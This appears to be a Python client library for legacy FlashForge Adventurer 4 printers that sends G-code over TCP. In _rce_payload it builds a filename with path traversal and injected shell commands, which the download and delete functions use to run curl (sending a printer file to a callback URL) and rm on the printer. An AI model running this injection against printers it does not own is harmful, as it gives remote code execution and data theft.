from __future__ import annotations

import fnmatch
import os
import re
import secrets
import socket
import time
from pathlib import Path
from urllib.parse import urlsplit
from dataclasses import replace
from typing import Callable

from .control import control_session, serialized
from .models import PrinterStatus
from .parser import parse_file_list, parse_info, parse_position, parse_status

ProgressCallback = Callable[[int, int], None]
ResponseCallback = Callable[[str, str], None]
M661_TIMEOUT = 12.0
M661_IDLE_TIMEOUT = 0.3
M661_MAX_BYTES = 1_048_576
M662_MAX_BYTES = 16_777_216
MAX_STORED_DOWNLOAD_BYTES = 100 * 1024 * 1024
MAX_SHELL_FILENAME_BYTES = 250
GX_MAGIC = b"xgcode 1.0\n\x00"
UPLOAD_FLUSH_DELAY = 3.0
UPLOAD_ACK_TIMEOUT = 20.0
UPLOAD_PREAMBLE = ("M601 S1", "M115", "M650", "M119")


class ProtocolError(RuntimeError):
    """Raised when a printer rejects a command or omits its completion ack."""


def _remaining(deadline: float) -> float:
    seconds = deadline - time.monotonic()
    if seconds <= 0:
        raise TimeoutError("Printer status deadline expired")
    return seconds


class FlashForgeClient:
    """Small TCP client for legacy FlashForge printers on port 8899.

    The investigated printer identified as Adventurer 4 firmware v2.2.4 (M115);
    earlier project notes refer to a separate v2.3.3-3.33 compatibility test.
    Commands are sent as `~GCODE\r\n`. Upload follows the AD4 sender protocol:
    a separate acknowledged preamble, then `M28 <size> 0:/user/name`, payload,
    and `M29` on the upload socket.
    """

    def __init__(self, host: str, port: int = 8899, timeout: float = 8.0) -> None:
        self.host = host
        self.port = port
        self.timeout = timeout

    @serialized
    def command(self, gcode: str, read_timeout: float | None = None) -> str:
        timeout = read_timeout or self.timeout
        with self._connect(timeout=timeout) as sock:
            self._send_command(sock, gcode)
            return self._read_response(sock, time.monotonic() + timeout)

    def status(self, *, deadline: float | None = None) -> PrinterStatus:
        """Read status with an optional absolute monotonic deadline for lock and TCP I/O."""
        lock_timeout = 2.0 if deadline is None else min(2.0, _remaining(deadline))
        read_timeout = min(self.timeout, 2.0)
        responses, errors = [], {}
        with control_session(self.host, self.port, timeout=lock_timeout):
            for code in ("M119", "M105", "M27"):
                if deadline is not None and time.monotonic() >= deadline:
                    break
                try:
                    if deadline is None:
                        response = self.command(code, read_timeout=read_timeout)
                    else:
                        command_deadline = min(deadline, time.monotonic() + read_timeout)
                        response = self._command_before(code, command_deadline)
                    if not response.strip():
                        errors[code] = "No response"
                    elif _is_rejection(response):
                        errors[code] = _response_detail(response)
                        response = ""
                    responses.append(response)
                except OSError as exc:
                    errors[code] = str(exc)
        status = parse_status(*responses)
        if not status.machine_status:
            errors.setdefault("M119", "MachineStatus missing")
        return replace(status, status_errors=errors)

    def info(self) -> dict[str, str]:
        """Return key/value fields reported by M115; firmware fields vary by model."""
        return parse_info(self.command("M115"))

    def position(self) -> dict[str, float]:
        return parse_position(self.command("M114"))

    @serialized
    def preview_bmp(self, remote_name: str) -> bytes:
        """Fetch the M662 BMP preview, requiring its ACK and complete BMP payload.

        The printer's preview response is binary. The BMP's declared file size is
        used to delimit it; responses without a preceding standalone ACK, a valid
        BMP header, or the complete bounded payload fail closed.
        """
        remote_path = _validated_remote_path(remote_name)
        basename = remote_path.rsplit("/", 1)[-1]
        if any(char.isspace() or ord(char) < 32 or ord(char) == 127 or char == ";" for char in basename):
            raise ValueError("preview filename must not contain whitespace, controls, or semicolons")
        with self._connect(timeout=self.timeout) as sock:
            self._send_command(sock, f"M662 {remote_path}")
            return self._read_m662_bmp(sock, self.timeout, M662_MAX_BYTES)

    def rename(self, new_name: str) -> str:
        """Set the reported printer name using the observed M610 <name> form."""
        new_name = _validated_gcode_token(new_name, "printer name")
        response = self.command(f"M610 {new_name}")
        _require_ack("M610 rename", response, "M610")
        return response

    def set_fan(self, speed: int) -> str:
        if isinstance(speed, bool) or not isinstance(speed, int) or not 0 <= speed <= 255:
            raise ValueError("fan speed must be an integer from 0 to 255")
        response = self.command(f"M106 S{speed}")
        _require_ack("M106 fan control", response, "M106")
        return response

    def fan_off(self) -> str:
        response = self.command("M107")
        _require_ack("M107 fan control", response, "M107")
        return response

    def set_chamber_fan(self) -> str:
        """Turn the enclosure/chamber fan on using the AD4 M651 command."""
        response = self.command("M651 P100")
        _require_ack("M651 chamber fan control", response, "M651")
        return response

    def chamber_fan_off(self) -> str:
        """Turn the enclosure/chamber fan off using M652."""
        response = self.command("M652")
        _require_ack("M652 chamber fan control", response, "M652")
        return response

    def light_on(self) -> str:
        """Turn the extruder light on using M146 white RGB."""
        response = self.command("M146 r255 g255 b255 F0")
        _require_ack("M146 extruder light control", response, "M146")
        return response

    def light_off(self) -> str:
        """Turn the extruder light off using M146 zero RGB."""
        response = self.command("M146 r0 g0 b0 F0")
        _require_ack("M146 extruder light control", response, "M146")
        return response

    @staticmethod
    def _listed_remote(remote_path: str, listed: list[str]) -> tuple[str, str]:
        normalized = _validated_remote_path(remote_path)
        if not normalized.startswith("/data/"):
            raise ValueError("only files in /data can be downloaded or deleted")
        known = [_validated_remote_path(item) for item in listed]
        if normalized not in known:
            raise ValueError("file is not in the current printer listing")
        basename = normalized[len("/data/"):]
        if not basename or any(ord(ch) < 32 or ord(ch) == 127 for ch in basename):
            raise ValueError("unsupported filename")
        return normalized, basename

    @staticmethod
    def _safe_glob(remote_path: str, listed: list[str]) -> str:
        """Return a shell glob that matches exactly one listed /data file.

        The firmware treats slashes and spaces specially and our earlier test
        proved that a leading '@' prevents pathname expansion. Build a glob
        made only of shell-safe characters and verify it against M661.
        """
        normalized, basename = FlashForgeClient._listed_remote(remote_path, listed)
        names = []
        for item in listed:
            path = _validated_remote_path(item)
            if path.startswith("/data/"):
                names.append(path[len("/data/"):])
        safe = set("ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789._-")
        candidates = []
        if all(ch in safe for ch in basename):
            candidates.append(basename)
        escaped = "".join(ch if ch in safe else "?" for ch in basename)
        candidates.append(escaped)
        for end in range(1, len(basename) + 1):
            prefix = basename[:end]
            if all(ch in safe for ch in prefix):
                candidates.append(prefix + "*")
            suffix = basename[-end:]
            if all(ch in safe for ch in suffix):
                candidates.append("*" + suffix)
        tokens = list(dict.fromkeys(re.findall(r"[A-Za-z0-9._-]{2,}", basename)))
        for token in tokens:
            candidates.append("*" + token + "*")
        tokens = list(dict.fromkeys(re.findall(r"[A-Za-z0-9]{2,}", basename)))
        for token in tokens:
            candidates.append("*" + token + "*")
        for width in (2, 3):
            for start in range(len(tokens)):
                for end in range(start + 1, len(tokens) + 1):
                    if width == 2:
                        combos = [(tokens[start], tokens[end - 1])] if end > start + 1 else []
                    else:
                        combos = [(tokens[start], tokens[m], tokens[end - 1])
                                  for m in range(start + 1, end - 1)]
                    for combo in combos:
                        candidates.append("*" + "*".join(combo) + "*")
        for pattern in sorted(set(candidates), key=len):
            if len(pattern.encode("utf-8")) > 150:
                continue
            matches = [name for name in names if fnmatch.fnmatchcase(name, pattern)]
            if matches == [basename]:
                return pattern
        raise ValueError("filename cannot be addressed safely within the printer name limit")

    @staticmethod
    def _rce_payload(prefix: str, command: str) -> str:
        """Build a filename accepted by M28 that executes command during M29."""
        if not re.fullmatch(r"[a-f0-9]{8,24}", prefix):
            raise ValueError("invalid temporary filename prefix")
        body = (
            f"../tmp/{prefix};"
            "S=$(printf\t\\\\57);"
            + command
        )
        cleanup = f";rm\t-f\t${{S}}tmp${{S}}{prefix}*;#"
        if len((body + cleanup).encode("utf-8")) <= MAX_SHELL_FILENAME_BYTES:
            body += cleanup
        else:
            body += ";#"
        if len(body.encode("utf-8")) > MAX_SHELL_FILENAME_BYTES:
            raise ValueError("filename payload exceeds the printer name limit")
        return body

    @staticmethod
    def _validated_callback_url(callback_url: str) -> str:
        url = urlsplit(callback_url)
        if (url.scheme != "http" or not url.hostname or url.username or url.password
                or url.query or url.fragment or not url.path.startswith("/")
                or not re.fullmatch(r"/[A-Za-z0-9_-]{16,64}", url.path)):
            raise ValueError("invalid callback URL")
        return callback_url

    @serialized
    def download_stored(self, remote_name: str, listed: list[str], callback_url: str,
                        response_callback: ResponseCallback | None = None) -> str:
        """Ask the printer to PUT one stored /data file to callback_url."""
        url = self._validated_callback_url(callback_url)
        normalized, _basename = self._listed_remote(remote_name, listed)
        pattern = self._safe_glob(normalized, listed)
        parsed = urlsplit(url)
        host, port = parsed.hostname, parsed.port or 80
        if not re.fullmatch(r"[0-9a-fA-F:.]+", host) or not 1 <= port <= 65535:
            raise ValueError("invalid callback host or port")
        token = parsed.path.strip("/")
        endpoint = f"http:${{S}}${{S}}{host}:{port}${{S}}{token}"
        prefix = secrets.token_hex(8)
        payload = self._rce_payload(
            prefix,
            f"curl\t--data-binary\t\"@$(printf\t%s\t${{S}}data${{S}}{pattern})\"\t{endpoint}",
        )
        with self._connect(timeout=max(self.timeout, 30.0)) as sock:
            self._send_command(sock, f"M28 0 0:/user/{payload}")
            m28 = self._read_until_exact_ok(sock, max(self.timeout, 20.0))
            _report_response(response_callback, "M28", m28)
            _require_exact_ok("M28 file request", m28)
            self._send_command(sock, "M29")
            m29 = self._read_until_exact_ok(sock, max(self.timeout, 30.0))
            _report_response(response_callback, "M29", m29)
            _require_exact_ok("M29 file request", m29)
        return normalized

    @serialized
    def delete_stored(self, remote_name: str, listed: list[str],
                      response_callback: ResponseCallback | None = None) -> str:
        """Delete one listed /data file through M28/M29 and verify its absence."""
        normalized, _basename = self._listed_remote(remote_name, listed)
        pattern = self._safe_glob(normalized, listed)
        prefix = secrets.token_hex(8)
        payload = self._rce_payload(
            prefix,
            f"rm\t-f\t${{S}}data${{S}}{pattern}",
        )
        with self._connect(timeout=max(self.timeout, 20.0)) as sock:
            self._send_command(sock, f"M28 0 0:/user/{payload}")
            m28 = self._read_until_exact_ok(sock, max(self.timeout, 20.0))
            _report_response(response_callback, "M28", m28)
            _require_exact_ok("M28 delete request", m28)
            self._send_command(sock, "M29")
            m29 = self._read_until_exact_ok(sock, max(self.timeout, 20.0))
            _report_response(response_callback, "M29", m29)
            _require_exact_ok("M29 delete request", m29)
        remaining = [_validated_remote_path(item) for item in parse_file_list(self.files_raw())]
        if normalized in remaining:
            raise ProtocolError(f"printer still lists {normalized!r} after delete")
        return normalized

    @serialized
    def files_raw(self) -> str:
        with self._connect(timeout=M661_TIMEOUT) as sock:
            self._send_command(sock, "M661")
            return self._read_until_idle(
                sock,
                timeout=M661_TIMEOUT,
                idle_timeout=M661_IDLE_TIMEOUT,
                max_bytes=M661_MAX_BYTES,
            )

    def files(self) -> list[str]:
        return parse_file_list(self.files_raw())

    @serialized
    def upload(
        self,
        local_file: str | os.PathLike[str],
        remote_name: str | None = None,
        progress: ProgressCallback | None = None,
        chunk_size: int = 4096,
        response_callback: ResponseCallback | None = None,
    ) -> str:
        path = Path(local_file)
        if not path.is_file():
            raise FileNotFoundError(path)

        remote = path.name if remote_name is None else remote_name
        remote_path = _validated_remote_path(remote)
        total = path.stat().st_size
        if total == 0:
            raise ValueError(f"local file must not be empty: {path}")
        sent = 0

        self._send_upload_preamble(response_callback)
        upload_path = _upload_remote_path(remote)

        with self._connect(timeout=max(self.timeout, UPLOAD_ACK_TIMEOUT)) as sock:
            self._send_command(sock, f"M28 {total} {upload_path}")
            m28_response = self._read_until_exact_ok(sock, UPLOAD_ACK_TIMEOUT)
            _report_response(response_callback, "M28", m28_response)
            _require_exact_ok("M28 upload start", m28_response)

            with path.open("rb") as fh:
                while True:
                    chunk = fh.read(chunk_size)
                    if not chunk:
                        break
                    sock.sendall(chunk)
                    sent += len(chunk)
                    if progress:
                        progress(sent, total)

            if sent != total or path.stat().st_size != total:
                raise ValueError(
                    f"local file changed during upload: expected {total} bytes, sent {sent}"
                )

            time.sleep(UPLOAD_FLUSH_DELAY)
            self._send_command(sock, "M29")
            m29_response = self._read_until_exact_ok(sock, UPLOAD_ACK_TIMEOUT)
            _report_response(response_callback, "M29", m29_response)
            _require_exact_ok("M29 upload completion", m29_response)

        return upload_path

    def _send_upload_preamble(self, response_callback: ResponseCallback | None) -> None:
        with self._connect(timeout=max(self.timeout, UPLOAD_ACK_TIMEOUT)) as sock:
            for gcode in UPLOAD_PREAMBLE:
                self._send_command(sock, gcode)
                response = self._read_until_exact_ok(sock, UPLOAD_ACK_TIMEOUT)
                _report_response(response_callback, gcode.split()[0], response)
                _require_exact_ok(f"{gcode} preamble", response)

    @serialized
    def upload_and_confirm_listed(
        self,
        local_file: str | os.PathLike[str],
        remote_name: str | None = None,
        progress: ProgressCallback | None = None,
        response_callback: ResponseCallback | None = None,
    ) -> str:
        """Upload a file and confirm M661 lists its basename, without selecting it.

        Listing presence does not verify the printer-side byte size or content.
        """
        path = Path(local_file)
        if not path.is_file():
            raise FileNotFoundError(path)
        remote_path = self.upload(
            path, remote_name, progress=progress, response_callback=response_callback
        )

        listing = self.files_raw()
        _report_response(response_callback, "M661", listing)
        requested_basename = remote_path.rsplit("/", 1)[-1]
        listed_paths = re.findall(r"(?:/data/|0:/user/)[^:\x00\r\n]+", listing)
        listed_basenames = {item.strip().rsplit("/", 1)[-1] for item in listed_paths}
        if requested_basename not in listed_basenames:
            raise ProtocolError(
                f"upload completed, but M661 did not list {requested_basename!r}; "
                "file presence could not be confirmed"
            )
        return remote_path

    @serialized
    def print_file(
        self, remote_name: str, response_callback: ResponseCallback | None = None
    ) -> str:
        remote_path = _validated_remote_path(remote_name)
        # Proven working on AD4: select SD file then start/resume SD print.
        select_response = self.command(f"M23 {remote_path}")
        _report_response(response_callback, "M23", select_response)
        _require_ack("M23 file selection", select_response)
        start_response = self.command("M24")
        _report_response(response_callback, "M24", start_response)
        _require_ack("M24 print start", start_response)
        return select_response + "\n" + start_response

    def pause(self) -> str:
        return self._job_action("M25", "pause")

    def resume(self) -> str:
        return self._job_action("M24", "resume")

    def cancel(self) -> str:
        return self._job_action("M26", "cancel")

    def _job_action(self, code: str, action: str) -> str:
        response = self.command(code)
        _require_ack(action, response)
        return response

    def _connect(self, timeout: float | None = None) -> socket.socket:
        sock = socket.create_connection((self.host, self.port), timeout=timeout or self.timeout)
        sock.settimeout(timeout or self.timeout)
        return sock

    def _command_before(self, gcode: str, deadline: float) -> str:
        with self._connect_before(deadline) as sock:
            sock.settimeout(_remaining(deadline))
            self._send_command(sock, gcode)
            return self._read_response(sock, deadline)

    def _connect_before(self, deadline: float) -> socket.socket:
        addresses = socket.getaddrinfo(self.host, self.port, type=socket.SOCK_STREAM)
        error = None
        for family, kind, protocol, _, address in addresses:
            timeout = _remaining(deadline)
            try:
                sock = socket.socket(family, kind, protocol)
                try:
                    sock.settimeout(timeout)
                    sock.connect(address)
                except BaseException:
                    sock.close()
                    raise
                return sock
            except OSError as exc:
                error = exc
        if error is not None:
            raise error
        raise OSError("No TCP addresses found for printer")

    @staticmethod
    def _send_command(sock: socket.socket, gcode: str) -> None:
        payload = f"~{gcode}\r\n".encode("utf-8")
        sock.sendall(payload)

    @staticmethod
    def _read_response(sock: socket.socket, deadline: float) -> str:
        chunks: list[bytes] = []
        while (remaining := deadline - time.monotonic()) > 0:
            sock.settimeout(remaining)
            try:
                data = sock.recv(8192)
            except socket.timeout:
                break
            if not data:
                break
            chunks.append(data)
            text = b"".join(chunks).decode("utf-8", errors="replace")
            if re.search(r"(?:^|\s)ok(?:\s|$)", text, flags=re.IGNORECASE):
                break
        return b"".join(chunks).decode("utf-8", errors="replace")

    @staticmethod
    def _read_available(sock: socket.socket, timeout: float) -> str:
        previous = sock.gettimeout()
        sock.settimeout(timeout)
        chunks: list[bytes] = []
        try:
            while True:
                try:
                    data = sock.recv(8192)
                except socket.timeout:
                    break
                if not data:
                    break
                chunks.append(data)
                if b"ok" in data:
                    break
        finally:
            sock.settimeout(previous)
        return b"".join(chunks).decode("utf-8", errors="replace")

    @staticmethod
    def _read_until_exact_ok(sock: socket.socket, timeout: float) -> str:
        sock.settimeout(timeout)
        deadline = time.monotonic() + timeout
        chunks: list[bytes] = []
        while time.monotonic() < deadline:
            sock.settimeout(max(0.001, deadline - time.monotonic()))
            try:
                data = sock.recv(8192)
            except socket.timeout:
                break
            if not data:
                break
            chunks.append(data)
            text = b"".join(chunks).decode("utf-8", errors="replace")
            if any(line.strip() == "ok" for line in text.splitlines()):
                return text
        return b"".join(chunks).decode("utf-8", errors="replace")

    @staticmethod
    def _read_until_idle(
        sock: socket.socket,
        timeout: float,
        idle_timeout: float,
        max_bytes: int,
    ) -> str:
        deadline = time.monotonic() + timeout
        chunks: list[bytes] = []
        total_bytes = 0
        while True:
            remaining = deadline - time.monotonic()
            if remaining <= 0:
                break
            sock.settimeout(min(idle_timeout, remaining))
            try:
                data = sock.recv(min(8192, max_bytes - total_bytes + 1))
            except socket.timeout:
                break
            if not data:
                break
            total_bytes += len(data)
            if total_bytes > max_bytes:
                raise ProtocolError(f"printer M661 response exceeds {max_bytes} byte limit")
            chunks.append(data)
        return b"".join(chunks).decode("utf-8", errors="replace")

    @staticmethod
    def _read_m662_bmp(sock: socket.socket, timeout: float, max_bytes: int) -> bytes:
        deadline = time.monotonic() + timeout
        received = bytearray()
        bmp_start: int | None = None
        expected_size: int | None = None
        while time.monotonic() < deadline:
            sock.settimeout(max(0.001, deadline - time.monotonic()))
            try:
                chunk = sock.recv(8192)
            except socket.timeout as exc:
                raise ProtocolError("timed out reading complete M662 BMP response") from exc
            if not chunk:
                raise ProtocolError("connection closed before complete M662 BMP response")
            received.extend(chunk)
            if bmp_start is None:
                bmp_start = received.find(b"BM")
            if bmp_start is not None:
                ack = bytes(received[:bmp_start]).decode("ascii", errors="ignore")
                if not any(line.strip().lower() == "ok" for line in ack.splitlines()):
                    if len(received) > max_bytes + 8192:
                        raise ProtocolError("M662 response has no standalone ACK before BMP")
                    continue
                if len(received) >= bmp_start + 6 and expected_size is None:
                    expected_size = int.from_bytes(received[bmp_start + 2:bmp_start + 6], "little")
                    if expected_size < 14 or expected_size > max_bytes:
                        raise ProtocolError(f"invalid M662 BMP size: {expected_size}")
                if expected_size is not None and len(received) >= bmp_start + expected_size:
                    return bytes(received[bmp_start:bmp_start + expected_size])
            elif len(received) > max_bytes + 8192:
                raise ProtocolError(f"M662 response exceeds {max_bytes} byte limit")
        raise ProtocolError("timed out reading complete M662 BMP response")


def _validated_remote_path(remote_name: str) -> str:
    if not isinstance(remote_name, str) or not remote_name:
        raise ValueError("remote filename must not be empty")
    if any(ord(char) < 32 or ord(char) == 127 for char in remote_name):
        raise ValueError("remote filename must not contain ASCII control characters")

    if remote_name.startswith("/data/"):
        basename = remote_name[len("/data/"):]
        if not basename or "/" in basename or "\\" in basename:
            raise ValueError("remote path must be a filename in /data, not a nested path")
    elif remote_name.startswith("0:/user/"):
        basename = remote_name[len("0:/user/"):]
        if not basename or "/" in basename or "\\" in basename:
            raise ValueError("remote path must be a filename in 0:/user, not a nested path")
    else:
        basename = remote_name
        if "/" in basename or "\\" in basename:
            raise ValueError("remote filename must be a simple name or /data/<basename>")

    if basename in {".", ".."}:
        raise ValueError("remote filename must not be a traversal path")
    if remote_name.startswith("0:/user/"):
        return f"0:/user/{basename}"
    return f"/data/{basename}"


def _upload_remote_path(remote_name: str) -> str:
    basename = remote_name.rsplit("/", 1)[-1]
    return f"0:/user/{basename}"


def _validated_gcode_token(value: str, label: str) -> str:
    if (not isinstance(value, str) or not value or value in {".", ".."}
            or any(char.isspace() or ord(char) < 32 or ord(char) == 127 for char in value)
            or any(char in value for char in "\\/;")):
        raise ValueError(f"{label} must be a simple G-code token")
    return value


def _report_response(callback: ResponseCallback | None, command: str, response: str) -> None:
    if callback is not None:
        callback(command, response)


def _has_positive_ack(response: str) -> bool:
    return bool(re.search(r"(?:^|\s)ok(?:\s|$)", response, flags=re.IGNORECASE))


def _is_rejection(response: str) -> bool:
    return bool(
        re.search(
            r"\b(?:not\s+ok|error|failed|failure|reject(?:ed|ion)?|denied|cannot|unable|invalid|not found|busy|no sd)\b",
            response,
            flags=re.IGNORECASE,
        )
    )


def _response_detail(response: str) -> str:
    detail = " ".join(response.split())
    return detail or "no response"


def _require_ack(action: str, response: str, command: str | None = None) -> None:
    if _is_rejection(response):
        raise ProtocolError(f"printer rejected {action}: {_response_detail(response)}")
    has_command_receipt = command is not None and bool(
        re.search(rf"\bcmd\s+{re.escape(command)}\s+received\b", response, flags=re.IGNORECASE)
    )
    if not _has_positive_ack(response) and not has_command_receipt:
        raise ProtocolError(f"printer did not acknowledge {action}: {_response_detail(response)}")


def _require_exact_ok(action: str, response: str) -> None:
    if _is_rejection(response):
        raise ProtocolError(f"printer rejected {action}: {_response_detail(response)}")
    if not any(line.strip() == "ok" for line in response.splitlines()):
        raise ProtocolError(f"printer did not acknowledge {action} with standalone ok: {_response_detail(response)}")
